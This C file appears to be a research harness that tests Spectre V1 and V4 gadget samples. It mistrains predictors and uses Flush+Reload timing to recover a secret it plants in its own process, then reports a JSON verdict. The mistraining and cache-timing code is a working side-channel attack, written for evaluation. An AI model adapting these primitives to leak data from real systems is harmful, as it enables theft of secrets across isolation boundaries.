/*
 * PROTOTYPE, throwaway. Ticket: .scratch/label-verification-replan/issues/06-poc-harness-design.md
 *
 * Our own FastSpec-style proof-of-concept harness (written from the paper's description,
 * no third-party code). One binary = this file + one gadget (.S) that exports `victim`.
 *
 *   test 2: full attack. The planted secret must be recovered through Flush+Reload.
 *   test 1: speculation off. Same loop with the mistraining removed (V1) or with
 *           store-bypass speculation disabled by prctl (V4). A recovery here means the
 *           sample leaks architecturally: verdict "broken".
 *
 * Gadget contract (the victim/attacker split):
 *   void victim(size_t x)       x is the attacker-controlled input
 *   harness-owned symbols the gadget may use: array1, array1_size, array2, temp,
 *   and for store bypass: ptr_slow, slot.  Probe stride is 512 (Kocher/FastSpec).
 *
 * Verdict words follow GLOSSARY.md: leak / broken / abstain. "no_recovery" is NOT safe:
 * the caller turns it into safe or abstain using the same-boot positive control.
 */
#define _GNU_SOURCE
#include <math.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <x86intrin.h>
#ifdef __linux__
#include <sched.h>
#include <sys/prctl.h>
#ifndef PR_SET_SPECULATION_CTRL
#define PR_SET_SPECULATION_CTRL 53
#define PR_GET_SPECULATION_CTRL 52
#define PR_SPEC_STORE_BYPASS 0
#define PR_SPEC_DISABLE (1UL << 2)
#endif
#endif

#define STRIDE 512
#define NVAL 256
/* Values 0..7 share the 4 KB page of probe line 0 (8 * 512). First i5 run: the in-bounds access
 * to line 0 made lines 1, 2 and 7 hit about 200/200 through the prefetcher. That page is never
 * scored and the secret never takes those values. */
#define SKIP 8

/* ---- memory the gadget sees ------------------------------------------------------- */
/* The bound sits alone on its cache line. Second i5 run: harness knobs (train_per) shared its
 * line, the attack loop re-read them after the flush, the bound came back into cache and the
 * V1 positive control recovered nothing. run.sh prints the addresses so this stays checked. */
struct { unsigned int v; uint8_t pad[60]; } bound_line __attribute__((aligned(64))) = {16, {0}};
#define array1_size (bound_line.v)
/* the gadget links against the plain symbol name */
#ifdef __APPLE__
__asm__(".globl _array1_size\n.set _array1_size, _bound_line");
#else
__asm__(".globl array1_size\n.set array1_size, bound_line");
#endif
uint8_t array1[16]; /* all zero: every in-bounds access touches probe line 0, which is ignored */
uint8_t pad1[64];
uint8_t array2[NVAL * STRIDE];
uint8_t temp = 0xff;
uint64_t pad2[8];
uint64_t *ptr_slow; /* V4: pointer the store goes through; flushed so its address is late */
uint64_t pad3[8];
uint64_t slot;      /* V4: holds the stale (malicious) index before the store */
uint64_t pad4[8];
uint64_t dummy_slot;

void victim(size_t x);

/* ---- knobs (all on the command line so the prototype can sweep them) --------------- */
static int n_bytes = 32;   /* secret length */
static int rounds = 0;     /* attack rounds per secret byte; 0 = class default (V1 200, V4 1000) */
static int min_hits = 0;   /* a byte is "guessed" only if its best value has this many hits; 0 = max(4, rounds/100) */
static int train_per = 5;  /* in-bounds calls per out-of-bounds call (V1), non-alias per alias (V4) */
static int t1_flush = 0;   /* test 1: still flush the bound / the store pointer? */
static double alpha = 1e-6;
static uint64_t thr;

static inline uint64_t time_access(volatile uint8_t *p) {
    unsigned int aux;
    uint64_t t0 = __rdtscp(&aux);
    (void)*p;
    uint64_t t1 = __rdtscp(&aux);
    return t1 - t0;
}

static int cmp_u64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

/* Timing threshold: median cached and median flushed reload time of a probe line. */
static int calibrate(uint64_t *hit_med, uint64_t *miss_med) {
    enum { N = 2001 };
    static uint64_t h[N], m[N];
    volatile uint8_t *p = &array2[77 * STRIDE];
    for (int i = 0; i < N; i++) {
        (void)*p;
        h[i] = time_access(p);
        _mm_clflush((void *)p);
        _mm_mfence();
        m[i] = time_access(p);
    }
    qsort(h, N, sizeof h[0], cmp_u64);
    qsort(m, N, sizeof m[0], cmp_u64);
    *hit_med = h[N / 2];
    *miss_med = m[N / 2];
    thr = (*hit_med + *miss_med) / 2;
    /* need a clear gap: 95th percentile of hits below the threshold, 5th of misses above */
    return h[N * 95 / 100] < thr && m[N * 5 / 100] > thr;
}

static void flush_probe(void) {
    for (int i = 0; i < NVAL; i++) _mm_clflush(&array2[i * STRIDE]);
}

static void reload(int *hits) {
    for (int i = 0; i < NVAL; i++) {
        int v = ((i * 167) + 13) & 255; /* mixed order, defeats the stride prefetcher */
        if (v < SKIP) continue;         /* page of line 0: architectural line plus its prefetched neighbours */
        if (time_access(&array2[v * STRIDE]) <= thr) hits[v]++;
    }
}

static void delay(void) {
    for (volatile int z = 0; z < 100; z++) {}
}

/* ---- class drivers: the attacker half ---------------------------------------------- */
static void round_v1(size_t malicious_x, int tries, int mistrain, int *hits) {
    size_t training_x = tries % array1_size;
    flush_probe();
    for (int j = 6 * train_per - 1; j >= 0; j--) {
        if (mistrain || t1_flush) _mm_clflush(&array1_size);
        delay();
        size_t x = malicious_x;
        if (mistrain) { /* branchless select: every (train_per+1)-th call is out of bounds */
            x = ((j % (train_per + 1)) - 1) & ~0xFFFFUL;
            x = (x | (x >> 16));
            x = training_x ^ (x & (malicious_x ^ training_x));
        }
        victim(x);
    }
    reload(hits);
}

static void round_v4(size_t malicious_x, int tries, int mistrain, int *hits) {
    (void)tries;
    flush_probe();
    for (int j = 6 * train_per - 1; j >= 0; j--) {
        int attack = !mistrain || (j % (train_per + 1)) == 0;
        /* non-alias calls reset the memory-disambiguation predictor */
        ptr_slow = attack ? &slot : &dummy_slot;
        slot = attack ? malicious_x : 0;
        _mm_mfence();
        delay();
        if (mistrain || t1_flush) _mm_clflush(&ptr_slow);
        _mm_mfence();
        victim(0); /* architecturally: slot = 0, then array1[0] -> probe line 0 */
    }
    reload(hits);
}

/* P(X >= k), X ~ Binomial(n, p): chance of k correct bytes by guessing */
static double binom_tail(int n, int k, double p) {
    double s = 0;
    for (int i = k; i <= n; i++)
        s += exp(lgamma(n + 1.0) - lgamma(i + 1.0) - lgamma(n - i + 1.0) + i * log(p) + (n - i) * log1p(-p));
    return s;
}

int main(int argc, char **argv) {
    const char *cls = "v1", *name = "?";
    int test = 2, cpu = 2;
    unsigned seed = 0;
    for (int i = 1; i + 1 < argc; i += 2) {
        const char *k = argv[i], *v = argv[i + 1];
        if (!strcmp(k, "--class")) cls = v;
        else if (!strcmp(k, "--test")) test = atoi(v);
        else if (!strcmp(k, "--name")) name = v;
        else if (!strcmp(k, "--cpu")) cpu = atoi(v);
        else if (!strcmp(k, "--seed")) seed = (unsigned)strtoul(v, 0, 10);
        else if (!strcmp(k, "--bytes")) n_bytes = atoi(v);
        else if (!strcmp(k, "--rounds")) rounds = atoi(v);
        else if (!strcmp(k, "--min-hits")) min_hits = atoi(v);
        else if (!strcmp(k, "--train-per")) train_per = atoi(v);
        else if (!strcmp(k, "--t1-flush")) t1_flush = atoi(v);
        else { fprintf(stderr, "unknown arg %s\n", k); return 2; }
    }
    int is_v4 = !strcmp(cls, "v4");
    int mistrain = (test == 2);
    /* i5 sweep: store bypass fires in about 6.4% of rounds (V1: about 99%), noise stays at 0-3 hits up to 2000 rounds */
    if (!rounds) rounds = is_v4 ? 1000 : 200;
    if (!min_hits) min_hits = rounds / 100 > 4 ? rounds / 100 : 4;
    const char *spec_off = "none";

#ifdef __linux__
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof set, &set)) perror("sched_setaffinity");
    if (is_v4 && test == 1) {
        /* V4 speculation-off run: keep the whole attack, turn store bypass off for this task */
        mistrain = 1;
        if (prctl(PR_SET_SPECULATION_CTRL, PR_SPEC_STORE_BYPASS, PR_SPEC_DISABLE, 0, 0) == 0) spec_off = "ssbd_prctl";
        else { perror("prctl ssbd"); spec_off = "FAILED"; }
    }
#else
    (void)cpu;
    if (is_v4 && test == 1) spec_off = "FAILED";
#endif
    if (!is_v4 && test == 1) spec_off = t1_flush ? "no_mistraining_flush" : "no_mistraining";

    /* secret on its own pages, far from array1; random bytes 8..255, fresh per seed */
    uint8_t *secret = mmap(0, 1 << 16, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    secret += 1 << 15;
    if (!seed) seed = (unsigned)__rdtsc();
    srand(seed);
    for (int i = 0; i < n_bytes; i++) secret[i] = SKIP + rand() % (NVAL - SKIP);
    memset(array2, 1, sizeof array2); /* back the probe pages */

    uint64_t hit_med, miss_med;
    int calib_ok = calibrate(&hit_med, &miss_med);

    int correct = 0, guessed = 0;
    char detail[4096] = "";
    if (calib_ok && strcmp(spec_off, "FAILED")) {
        for (int b = 0; b < n_bytes; b++) {
            int hits[NVAL] = {0};
            size_t malicious_x = (size_t)(&secret[b] - array1);
            volatile uint8_t warm = secret[b]; /* secret is in cache, as in the reference PoC */
            (void)warm;
            for (int t = 0; t < rounds; t++)
                (is_v4 ? round_v4 : round_v1)(malicious_x, t, mistrain, hits);
            int best = SKIP;
            for (int v = SKIP + 1; v < NVAL; v++) if (hits[v] > hits[best]) best = v;
            int g = hits[best] >= min_hits;
            guessed += g;
            correct += g && best == secret[b];
            char one[64];
            snprintf(one, sizeof one, "%s[%d,%d,%d]", b ? "," : "", secret[b], g ? best : -1, hits[best]);
            strncat(detail, one, sizeof detail - strlen(detail) - 1);
        }
    }
    double p = binom_tail(n_bytes, correct, 1.0 / (NVAL - SKIP));
    const char *verdict;
    if (!calib_ok) verdict = "abstain_no_timing_gap";
    else if (!strcmp(spec_off, "FAILED")) verdict = "abstain_no_speculation_off";
    else if (test == 1) verdict = p < alpha ? "broken" : "not_broken";
    else verdict = p < alpha ? "leak" : "no_recovery";

    printf("{\"gadget\":\"%s\",\"class\":\"%s\",\"test\":%d,\"speculation_off\":\"%s\",\"verdict\":\"%s\","
           "\"bytes\":%d,\"guessed\":%d,\"correct\":%d,\"p_chance\":%.3g,\"alpha\":%.0e,"
           "\"rounds\":%d,\"min_hits\":%d,\"train_per\":%d,\"seed\":%u,"
           "\"hit_med\":%llu,\"miss_med\":%llu,\"thr\":%llu,\"secret_guess_hits\":[%s]}\n",
           name, cls, test, spec_off, verdict, n_bytes, guessed, correct, p, alpha, rounds, min_hits, train_per,
           seed, (unsigned long long)hit_med, (unsigned long long)miss_med, (unsigned long long)thr, detail);
    return 0;
}
